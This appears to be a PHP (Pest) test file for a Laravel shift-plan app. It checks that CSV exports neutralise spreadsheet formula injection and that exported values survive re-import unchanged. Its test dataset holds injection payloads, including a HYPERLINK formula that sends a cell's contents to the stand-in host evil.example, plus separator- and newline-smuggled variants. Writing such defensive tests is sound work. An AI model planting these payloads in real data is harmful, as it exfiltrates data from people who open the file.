<?php

use App\Models\Plan;
use App\Models\User;
use Illuminate\Http\UploadedFile;

/**
 * Every cell a spreadsheet would make of the file, for the given separator.
 *
 * @return list<string>
 */
function spreadsheetCells(string $csv, string $separator): array
{
    $file = fopen('php://memory', 'w+');
    fwrite($file, $csv);
    rewind($file);

    $cells = [];
    while (($row = fgetcsv($file, separator: $separator, escape: '')) !== false) {
        array_push($cells, ...array_map(strval(...), $row));
    }

    return $cells;
}

dataset('formulas', [
    'equals' => '=HYPERLINK("https://evil.example/?"&J2;"x")',
    'plus' => '+1+1',
    'minus' => '-1+1',
    'at' => '@SUM(1)',
    'tab' => "a\t=1+1",
    'after an escaped quote' => 'x\",=1+1',
    'after a semicolon' => 'x;=1+1;',
    'quoted after a semicolon' => 'x;"=1+1";',
    'on a new line' => "x\n=1+1",
    'already prefixed' => "'=1+1",
]);

test('no exported cell starts a formula', function (string $value): void {
    $owner = User::factory()->create();
    $shift = createShiftForPlan(createOwnedPlan($owner));
    $shift->subscriptions()->create(['name' => $value, 'email' => 'jane@example.com', 'phone' => '+49 1520 1234567', 'comment' => $value]);

    $csv = $this->actingAs($owner)->get(route('plan.export', $shift->plan))->streamedContent();

    // a spreadsheet splits at commas or semicolons, depending on its language
    foreach ([',', ';'] as $separator) {
        foreach (spreadsheetCells($csv, $separator) as $cell) {
            expect($cell)->not->toMatch('/^["\s]*[=+\-@]/');
        }
    }
})->with('formulas');

test('importing an export restores the original values', function (string $value): void {
    $owner = User::factory()->create();
    $plan = createOwnedPlan($owner);
    $plan->update(['title' => $value]);
    $shift = createShiftForPlan($plan);
    $shift->update(['title' => $value]);
    $shift->subscriptions()->create(['name' => $value, 'email' => 'jane@example.com', 'phone' => '+49 1520 1234567', 'comment' => $value]);

    $csv = $this->actingAs($owner)->get(route('plan.export', $plan))->streamedContent();
    $this->post(route('plan.import'), ['import' => UploadedFile::fake()->createWithContent('plan.csv', $csv)])
        ->assertSessionHasNoErrors()
        ->assertRedirect();

    $imported = Plan::latest('id')->firstOrFail();
    $subscription = $imported->shifts()->firstOrFail()->subscriptions()->firstOrFail();

    expect($imported->id)->not->toBe($plan->id)
        ->and($imported->title)->toBe($value)
        ->and($imported->shifts()->firstOrFail()->title)->toBe($value)
        ->and($subscription->name)->toBe($value)
        ->and($subscription->comment)->toBe($value)
        ->and($subscription->phone)->toBe('+49 1520 1234567');
})->with('formulas');
